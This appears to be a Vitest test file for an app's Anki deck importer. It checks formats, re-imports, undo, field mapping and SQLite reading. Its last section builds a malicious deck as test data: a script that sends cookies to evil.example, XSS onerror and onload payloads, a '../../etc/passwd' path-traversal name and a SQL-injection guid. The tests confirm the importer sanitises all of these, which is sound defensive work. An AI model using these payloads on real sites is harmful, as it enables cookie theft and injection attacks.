import { unzipSync, zipSync } from 'fflate';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { dayOf, startOf } from '../src/shared/memory.ts';
import type { Brought } from '../src/shared/bring.ts';
import { inMemory } from '../src/server/bring/bytes.ts';
import { Sqlite } from '../src/server/bring/sqlite.ts';
import { basic, cloze, database, pack, png, reversed, typed, wav, type FakeDeck, type Format } from './fixtures/bring/anki.ts';
import { world, type Person, type World } from './world.ts';

const DAY = 86_400_000, tz = 'America/Chicago', NOW = Date.UTC(2026, 11, 22, 18), today = dayOf(NOW, tz), born = startOf(today - 700, tz) / 1000, at = (daysAgo: number, hour = 14) => startOf(today - daysAgo, tz) + hour * 3_600_000 - 4 * 3_600_000;
/** The number Anki would have for a card due in this many days. */
const due = (days: number) => 700 + days;
const spanish = (): FakeDeck => ({
  born, types: [basic, reversed, cloze, typed], media: { 'perro.wav': wav, 'mapa.png': png },
  notes: [
    { guid: 'dog', type: 'Basic', deck: 'Spanish::Vocabulary', tags: 'animals', fields: ['el perro [sound:perro.wav]', 'the <b>dog</b>'], cards: [{ ord: 0, type: 2, due: due(12), days: 30, log: [[at(48), 3, 0], [at(47), 3], [at(41), 3], [at(18), 3]] }] },
    // Known well one way round, barely the other.
    { guid: 'apple', type: reversed.name, deck: 'Spanish::Vocabulary', fields: ['la manzana', 'the apple'], cards: [{ ord: 0, type: 2, due: due(90), days: 180, log: [[at(300), 3, 0], [at(297), 3], [at(280), 3], [at(230), 3], [at(90), 3]] }, { ord: 1, type: 2, due: due(1), days: 5, lapses: 1, log: [[at(20), 3, 0], [at(17), 1], [at(17, 15), 3, 2], [at(4), 3]] }] },
    { guid: 'speak', type: typed.name, deck: 'Spanish::Grammar', fields: ['I speak (hablar)', 'hablo'], cards: [{ ord: 0, type: 2, due: due(-40), days: 8, log: [[at(60), 3, 0], [at(48), 3]] }] },
    { guid: 'red', type: 'Basic', deck: 'Spanish::Vocabulary', fields: ['rojo', 'red'], cards: [{ ord: 0, due: 3 }] },
    { guid: 'where', type: 'Basic', deck: 'Spanish::Vocabulary', fields: ['<img src="mapa.png">', 'Spain'], cards: [{ ord: 0, due: 4 }] },
    { guid: 'cell', type: 'Cloze', deck: 'Biology', fields: ["{{c1::Mitochondria}} make most of a cell's {{c2::ATP::molecule}}.", 'Found in nearly all eukaryotes.'], cards: [{ ord: 0, type: 2, due: due(3), days: 7, data: { s: 7.7, d: 5.1, dr: 0.85 }, log: [[at(11), 3, 0], [at(4), 3]] }, { ord: 1, type: 2, due: due(5), days: 9, data: { s: 9.4, d: 5.1, dr: 0.85 }, log: [[at(11, 15), 3, 0], [at(4, 15), 3]] }] },
    { guid: 'leech', type: 'Basic', deck: 'Biology', tags: 'leech', fields: ['Name the three domains of life', 'Archaea<br>Bacteria<br>Eukarya'], cards: [{ ord: 0, type: 2, queue: -1, due: due(-200), days: 1, lapses: 8, log: [[at(220), 1, 0], [at(219), 1], [at(218), 3], [at(217), 1]] }] },
  ],
});

let w: World; beforeAll(async () => { w = await world(); w.clock(NOW); }, 60_000); afterAll(() => w.stop());
const send = async (p: Person, bytes: Uint8Array, name: string) => ((await (await p.raw('api/v2/files?name=' + encodeURIComponent(name), { method: 'POST', body: bytes as unknown as BodyInit })).json()) as { id: string }).id;
export const bring = async (p: Person, bytes: Uint8Array, name = 'deck.apkg', more: { into?: string } = {}): Promise<Brought> => { const { job } = await p.call('import', { file: await send(p, bytes, name), ...more }); await w.settled(60_000); return p.call('receipt', { job }); };
const say = (r: Brought) => Object.fromEntries(r.brought.map((b) => [b.say, b.n]));

describe.each<Format>(['newest', 'older', 'oldest'])('an Anki package, %s format', (format) => {
  let p: Person, r: Brought; beforeAll(async () => { p = await w.person(); r = await bring(p, pack(spanish(), format)); }, 60_000);
  it('comes in whole, and the receipt says so', () => {
    expect(r.error).toBe(''); expect(r.state).toBe('done');
    expect(r.topics.map((t) => [t.title, t.ideas])).toEqual([['Biology', 2], ['Spanish', 5]]);
    expect(say(r)).toMatchObject({ 'notes, each now an idea': 7, 'cards, now questions': 9, 'past reviews': 23, 'due dates, kept to the day': 3, 'was overdue. It comes back first': 1, 'pictures and sounds': 2, 'was suspended, so it is put away': 1 });
    expect(r.left).toEqual([]);
  });
  it('keeps the day each thing was due, by the side known least', async () => {
    const rows = (await w.db.prepare("SELECT i.origin, m.due, m.solid, m.reps, m.lapses FROM memory m JOIN idea i ON i.id=m.idea WHERE i.owner=? AND i.archived_at=0").bind(p.id).all<{ origin: string; due: number; solid: number; reps: number; lapses: number }>()).results, by = Object.fromEntries(rows.map((x) => [x.origin.slice(5), x]));
    expect(dayOf(by.dog!.due, tz) - today).toBe(12); expect(dayOf(by.apple!.due, tz) - today).toBe(1); expect(dayOf(by.cell!.due, tz) - today).toBe(3); expect(dayOf(by.speak!.due, tz) - today).toBe(0);
    expect(by.apple).toMatchObject({ reps: 3, lapses: 1, solid: 1 }); expect(by.red).toBeUndefined();
  });
  it('asks what the cards asked, and shows the picture that was on them', async () => {
    const q = Object.fromEntries((await w.db.prepare("SELECT i.origin || ':' || q.rowid % 1 o, q.prompt, q.answer, q.why, q.media, q.body, q.state FROM question q JOIN idea i ON i.id=q.idea WHERE i.owner=? ORDER BY q.rowid").bind(p.id).all<{ o: string; prompt: string; answer: string; why: string; media: string; body: string; state: string }>()).results.map((x) => [x.prompt, x]));
    expect(q['el perro']).toMatchObject({ answer: 'the dog' }); expect(q['el perro']!.media).toMatch(/"kind":"audio","src":"media\/file\/f_/);
    expect(q["Mitochondria make most of a cell's ____ (molecule)."]).toMatchObject({ answer: 'ATP', why: 'Found in nearly all eukaryotes.' }); expect(q['the apple']).toMatchObject({ answer: 'la manzana' });
    const picture = (JSON.parse(q['What is this?']!.media) as { src: string }).src.split('/').at(-1)!; expect(await (await w.files.get('files/' + picture))!.arrayBuffer()).toHaveProperty('byteLength', png.length);
    expect(await w.db.prepare('SELECT type, size, name FROM file WHERE id=?').bind(picture).first()).toEqual({ type: 'image/png', size: png.length, name: 'mapa.png' });
  });
  it('puts the reviews in the log, and only the day’s first look moves a memory', async () => {
    const list = (await w.db.prepare("SELECT a.at, a.outcome, a.counts, a.asked, a.via FROM answer a JOIN idea i ON i.id=a.idea WHERE i.owner=? AND i.origin='anki:apple' ORDER BY a.at").bind(p.id).all<{ at: number; outcome: string; counts: number; asked: string; via: string }>()).results;
    expect(list.length).toBe(9); expect(list.filter((x) => x.counts).map((x) => x.outcome)).toEqual(['right', 'miss', 'right']); expect(JSON.parse(list.at(-1)!.asked)).toEqual({ prompt: 'the apple' }); expect(list.every((x) => x.via === 'import')).toBe(true);
  });
});

describe('coming back', () => {
  it('adds nothing the second time', async () => {
    const p = await w.person(), file = pack(spanish(), 'newest'), first = await bring(p, file), again = await bring(p, file), count = (t: string) => w.db.prepare(`SELECT COUNT(*) n FROM ${t} WHERE owner=?`).bind(p.id).first<number>('n');
    expect(first.state + again.state).toBe('donedone'); expect(say(again)).toEqual({ 'were here already': 7 }); expect(again.left).toEqual([]);
    expect([await count('idea'), await count('question'), await count('answer'), await count('topic')]).toEqual([7, 9, 23, 2]);
  });
  it('brings what they did in Anki since, unless they have answered it here', async () => {
    const p = await w.person(), deck = spanish(); await bring(p, pack(deck, 'newest'));
    const speak = (await w.db.prepare("SELECT q.id FROM question q JOIN idea i ON i.id=q.idea WHERE i.owner=? AND i.origin='anki:speak'").bind(p.id).first<string>('id'))!; await p.call('answer', { question: speak, reply: { text: 'hablo' } });
    const notes = [...deck.notes].map((n) => (n.guid === 'dog' ? { ...n, cards: [{ ...n.cards[0]!, due: due(64), days: 60, log: [...n.cards[0]!.log!, [at(0, 9), 3] as [number, number]] }] } : n.guid === 'speak' ? { ...n, cards: [{ ...n.cards[0]!, due: due(-20), log: [...n.cards[0]!.log!, [at(30), 1] as [number, number]] }] } : n));
    const r = await bring(p, pack({ ...deck, notes: [...notes, { guid: 'blue', type: 'Basic', deck: 'Spanish::Vocabulary', fields: ['azul', 'blue'], cards: [{ ord: 0 }] }] }, 'newest'));
    expect(say(r)).toMatchObject({ 'note, now an idea': 1, 'were here already': 7, 'reviews made since last time': 2 });
    const dues = Object.fromEntries((await w.db.prepare('SELECT i.origin, m.due, m.reps FROM memory m JOIN idea i ON i.id=m.idea WHERE i.owner=?').bind(p.id).all<{ origin: string; due: number; reps: number }>()).results.map((x) => [x.origin, x]));
    expect(dayOf(dues['anki:dog']!.due, tz) - today).toBe(64); expect(dues['anki:speak']!.reps).toBe(3); expect(dues['anki:speak']!.due).toBeGreaterThan(NOW);
  });
  it('goes on from what they knew: the first answer here is the next one, not the first', async () => {
    const p = await w.person(), deck = spanish(), [dog] = [...deck.notes]; dog!.cards[0]!.due = due(0); await bring(p, pack(deck, 'newest'));
    const memory = async () => (await w.db.prepare("SELECT m.idea, m.s, m.reps, m.lapses, m.due FROM memory m JOIN idea i ON i.id=m.idea WHERE i.owner=? AND i.origin='anki:dog'").bind(p.id).first<{ idea: string; s: number; reps: number; lapses: number; due: number }>())!, was = await memory();
    const question = (await w.db.prepare('SELECT id FROM question WHERE idea=?').bind(was.idea).first<string>('id'))!, given = await p.call('answer', { question, reply: { text: 'the dog' } }), right = await memory();
    expect(right.reps).toBe(was.reps + 1); expect(right.lapses).toBe(0); expect(right.s).toBeGreaterThan(was.s); expect((right.due - NOW) / DAY).toBeGreaterThan(30);
    // Judged again, it is worked out again from what came in, and nothing before it is lost.
    await p.call('overrule', { answer: (given as { id: string }).id, outcome: 'miss' }); const missed = await memory(); expect(missed.reps).toBe(was.reps + 1); expect(missed.lapses).toBe(1); expect(missed.s).toBeLessThan(was.s);
  });
  it('takes out only what a grown collection added, and brings that back too', async () => {
    const p = await w.person(), deck = spanish(), ideas = async () => (await p.call('library', {})).topics.flatMap((t) => t.ideas).length, blue = { guid: 'blue', type: 'Basic', deck: 'Spanish::Vocabulary', fields: ['azul', 'blue'], cards: [{ ord: 0 }] }, grown = pack({ ...deck, notes: [...deck.notes, blue] }, 'newest'); let minute = 0; const later = () => w.clock(NOW + ++minute * 60_000);
    await bring(p, pack(deck, 'newest')); later(); const first = await ideas(), more = await bring(p, grown); expect([more.ideas, await ideas()]).toEqual([1, first + 1]);
    later(); await p.call('undo', { event: more.event }); expect(await ideas()).toBe(first); expect((await p.call('receipt', { job: more.id })).undone).toBe(true);
    // What went with an import comes back with the file. What someone deleted by itself stays deleted.
    later(); const again = await bring(p, grown); expect(say(again)).toEqual({ 'is back, as it was': 1, 'were here already': 7 }); expect(again.left).toEqual([]); expect(await ideas()).toBe(first + 1);
    later(); await p.call('undo', { event: again.event }); expect(await ideas()).toBe(first); later(); await bring(p, grown); later();
    const gone = (await w.db.prepare("SELECT id FROM idea WHERE owner=? AND origin='anki:blue'").bind(p.id).first<string>('id'))!; await p.call('remove', { ids: [gone] }); expect((await bring(p, grown)).left).toEqual([{ say: 'idea you had deleted here stays deleted', n: 1, examples: ['azul'] }]); expect(await ideas()).toBe(first); w.clock(NOW);
  });
  it('can be taken out again, and brought back', async () => {
    const p = await w.person(), file = pack(spanish(), 'newest'), r = await bring(p, file); await p.call('undo', { event: r.event });
    expect((await p.call('library', {})).topics.length).toBe(0);
    const back = await bring(p, file), lib = await p.call('library', {}); expect(back.state).toBe('done'); expect(say(back)).toEqual({ 'are back, as they were': 7 }); expect(back.ideas).toBe(0); expect(back.topics.map((t) => t.ideas)).toEqual([2, 5]); expect(lib.topics.map((t) => t.ideas.length)).toEqual([1, 5]);    // the one they had put away stays put away
  });
  it('goes into a topic they choose', async () => {
    const p = await w.person(), { topic } = await p.call('write_topic', { title: 'Languages', ideas: [{ title: 'Hello', claim: 'Hola means hello.', questions: [{ prompt: 'What does hola mean?', answer: 'hello' }] }] });
    const r = await bring(p, pack(spanish(), 'older'), 'deck.apkg', { into: topic }), lib = await p.call('library', {}), t = lib.topics.find((x) => x.id === topic)!;
    expect(r.topics).toEqual([{ id: topic, title: 'Languages', ideas: 8 }]); expect([...new Set(t.ideas.map((i) => i.section))].sort()).toEqual(['', 'Biology', 'Spanish · Grammar', 'Spanish · Vocabulary']);
    await p.call('undo', { event: r.event }); expect((await p.call('library', {})).topics.find((x) => x.id === topic)!.ideas.length).toBe(1);
  });
});

describe('a note type with a field for everything', () => {
  const people = { name: 'People', fields: ['Name', 'Dates', 'Known for'], templates: [['Card 1', '{{Name}}', '{{FrontSide}}<hr id=answer>{{Dates}}<br>{{Known for}}']] as [string, string, string][] }, NAMES = ['Ada Lovelace', 'Marie Curie', 'Alan Turing', 'Grace Hopper'];
  const notes = Array.from({ length: 1500 }, (_, i) => ({ guid: `p${i}`, type: 'People', deck: 'People', fields: [`${NAMES[i % 4]} ${i}`, `${1800 + (i % 90)}-1950`, `Discovery number ${i}`], cards: [{ ord: 0 }] })), file = () => pack({ born, types: [people, basic], notes: [...notes, { guid: 'b', type: 'Basic', deck: 'People', fields: ['rojo', 'red'], cards: [{ ord: 0 }] }] }, 'newest');
  const answers = async (p: Person) => (await w.db.prepare("SELECT q.answer FROM question q JOIN idea i ON i.id=q.idea WHERE q.owner=? AND i.origin IN ('anki:p0','anki:p1499') ORDER BY i.origin").bind(p.id).all<{ answer: string }>()).results.map((x) => x.answer), decisions = (from: number) => w.models.calls.slice(from).filter((c) => c.path.includes('decisions')).length;
  it('is asked about once, and every note follows', async () => {
    w.models.decide = (id, q) => (id === 'main' ? Object.entries(q.criteria as Record<string, string>).find(([, says]) => says.includes('Known for'))?.[0] : id.startsWith('also_') ? 'no' : undefined);
    const p = await w.person(), from = w.models.calls.length, r = await bring(p, file()); w.models.decide = () => undefined; expect(r).toMatchObject({ state: 'done', ideas: 1501 }); expect(decisions(from)).toBe(1); expect(await answers(p)).toEqual(['Discovery number 0', 'Discovery number 1499']);
  }, 60_000);
  it('goes by the names when nobody can tell', async () => {
    w.models.decide = (id) => (id === 'main' ? ['field_1', 0.4] : undefined); const p = await w.person(); await bring(p, file()); expect((await answers(p))[0]!.split('\n')[0]).toBe('1800-1950'); w.models.decide = () => undefined;
    w.models.fail = { status: 500, times: 1000 }; const o = await w.person(), from = w.models.calls.length, r = await bring(o, file()).finally(() => { w.models.fail = null; }); expect(r).toMatchObject({ state: 'done', ideas: 1501 }); expect((await answers(o))[0]!.split('\n')[0]).toBe('1800-1950'); expect(decisions(from)).toBe(2);
  }, 60_000);
});

describe('the file itself', () => {
  it('is read as SQLite wrote it, by number or in the order of the file', async () => {
    for (const page of [512, 4096, 65_536]) {
      let want: unknown[] = [], tags: unknown[] = []; const bytes = database((db) => {
        db.exec(`PRAGMA page_size=${page}; CREATE TABLE log (id integer primary key, a, b text); CREATE TABLE tags (tag text, n integer, PRIMARY KEY (n, tag)) without rowid; BEGIN`); const put = db.prepare('INSERT INTO log VALUES (?,?,?)'), tag = db.prepare('INSERT INTO tags VALUES (?,?)');
        for (let i = 0; i < 3000; i++) { put.run(((i * 7919) % 3001) * 1e9 + 1, [null, i, -i * 1e9, i / 3][i % 4]!, i % 500 ? `x${i}` : 'é'.repeat(20_000)); tag.run(`t${i}`, i % 50); }
        db.exec('COMMIT; DELETE FROM log WHERE id % 5 = 0'); want = db.prepare('SELECT id, a, b FROM log ORDER BY id').all().map((r) => Object.values(r)); tags = db.prepare('SELECT tag, n FROM tags ORDER BY n, tag').all().map((r) => Object.values(r));
      });
      const db = await Sqlite.open(inMemory(bytes)), all = async (table: string, columns: string[], anyhow?: boolean) => { const out: unknown[][] = []; for await (const p of db.rows(table, columns, anyhow)) out.push(...p); return out; };
      expect(await all('log', ['id', 'a', 'b'])).toEqual(want); expect((await all('log', ['id', 'a', 'b'], true)).sort((x, y) => Number(x[0]) - Number(y[0]))).toEqual(want); expect(await all('tags', ['tag', 'n'])).toEqual(tags);
    }
  });
  it('may have pictures pasted into its text, and notes as long as a book', async () => {
    const p = await w.person(), photo = Buffer.concat([png, Buffer.alloc(2_500_000)]), deck = pack({ born, types: [basic], media: {}, notes: [
      { guid: 'photo', type: 'Basic', deck: 'Heavy', fields: [`Which bone? <img class="x" src="data:image/png;base64,${photo.toString('base64')}">`, 'The scaphoid'], cards: [{ ord: 0 }] },
      { guid: 'drawn', type: 'Basic', deck: 'Heavy', fields: ["Which shape? <img src='data:image/svg+xml;utf8,<svg/>'>", 'A square'], cards: [{ ord: 0 }] },
      { guid: 'book', type: 'Basic', deck: 'Heavy', fields: ['Who wrote it?', '漢字"\\'.repeat(700_000)], cards: [{ ord: 0 }] },
    ] }, 'newest'), r = await bring(p, deck);
    expect(r.error).toBe(''); expect(say(r)).toMatchObject({ 'notes, each now an idea': 3, 'picture or sound': 1 }); expect(r.left).toEqual([expect.objectContaining({ n: 1, say: expect.stringContaining('cannot be shown safely') })]);
    const look = await w.db.prepare(`SELECT q.media, f.size, f.type FROM question q JOIN file f ON q.media LIKE '%' || f.id || '%' WHERE q.owner=?`).bind(p.id).first<{ media: string; size: number; type: string }>(); expect(look).toMatchObject({ size: photo.length, type: 'image/png' });
    expect(await w.db.prepare('SELECT MAX(LENGTH(raw)) n FROM original WHERE owner=?').bind(p.id).first<number>('n')).toBeLessThan(900_000);
    const again = await bring(p, deck); expect(say(again)).toEqual({ 'were here already': 3 }); expect(again.left.filter((l) => /changed/.test(l.say))).toEqual([]);
  });
});

describe('a deck that means harm', () => {
  it('gives nothing but words', async () => {
    const p = await w.person(), nasty = '<script>fetch("https://evil.example/"+document.cookie)</script><img src=x onerror=alert(1)><svg onload=alert(2)><a href="javascript:alert(3)">click</a><iframe src="https://evil.example"></iframe><style>*{display:none}</style>';
    const r = await bring(p, pack({
      born, media: { 'evil.svg': new TextEncoder().encode('<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>'), 'fake.png': new TextEncoder().encode('<html><script>alert(1)</script>'), '../../etc/passwd': png, 'ok.png': png },
      types: [{ name: '<img src=x onerror=alert(9)>', fields: ['Front', 'Back'], templates: [['Card 1', '<script>alert(1)</script>{{Front}}', '{{FrontSide}}<hr id=answer>{{Back}}<img src=x onerror=alert(4)>']] }, basic],
      notes: [
        { guid: 'x1', type: '<img src=x onerror=alert(9)>', deck: '<script>alert(5)</script>', tags: '<script>', fields: [`What is it? ${nasty}`, `An answer ${nasty}`], cards: [{ ord: 0 }] },
        { guid: "x2'; DROP TABLE idea; --", type: 'Basic', deck: '../../up', fields: ['<img src="evil.svg"><img src="ok.png">which?', '<img src="../../etc/passwd"> \u0000 &lt;script&gt;alert(6)&lt;/script&gt;'], cards: [{ ord: 0 }] },
        { guid: 'x3', type: 'Basic', deck: 'a', fields: ['{{c1::' .repeat(5000), '<div>'.repeat(20_000) + 'deep'], cards: [{ ord: 0 }] },
        { guid: 'x4', type: 'Basic', deck: 'a', fields: ['<img src="https://evil.example/track.gif">Tracked?', '<img src="fake.png">Yes'], cards: [{ ord: 0 }] },
      ],
    }, 'older'));
    expect(r.state).toBe('done');
    const rows = JSON.stringify([(await w.db.prepare('SELECT title, claim, text, section FROM idea WHERE owner=?').bind(p.id).all()).results, (await w.db.prepare('SELECT prompt, answer, why, parts, media, body FROM question WHERE owner=?').bind(p.id).all()).results]);
    // The last one was typed as text (&lt;script&gt;), so it stays the text it was.
    expect(rows.replaceAll('<script>alert(6)</script>', '').replace('<script>alert</script>', '')).not.toMatch(/<script|onerror|<img|<svg|javascript:|evil\.example|<iframe|display:none/i);
    expect((await w.db.prepare('SELECT name, type FROM file WHERE owner=?').bind(p.id).all()).results).toEqual([{ name: 'ok.png', type: 'image/png' }]);
    expect(r.left.map((l) => l.say).join('\n')).toMatch(/scripts?/); expect(r.left.map((l) => l.say).join('\n')).toMatch(/another website|other websites/);
  });
  it('says so when the file is broken, and leaves nothing half made', async () => {
    const p = await w.person(), good = pack(spanish(), 'oldest'), cut = good.slice(0, good.length - 400), noise = new Uint8Array(5000).map((_, i) => (i * 97) & 255);
    await expect(p.call('import', { file: await send(p, noise, 'x.apkg') })).rejects.toMatchObject({ code: 'bad_input' }); await expect(p.call('import', { file: await send(p, cut, 'x.apkg') })).rejects.toMatchObject({ code: 'bad_input' });
    // A sound zip with a collection in it that breaks off half way.
    const inside = unzipSync(pack(spanish(), 'oldest')), broken = inside['collection.anki2']!.slice(); broken.fill(0x55, 4096 * 2); const r = await bring(p, zipSync({ 'collection.anki2': broken, media: inside.media! }));
    expect(r.state).toBe('failed'); expect(r.error).toMatch(/damaged/); expect((await p.call('library', {})).topics).toEqual([]);
  });
});
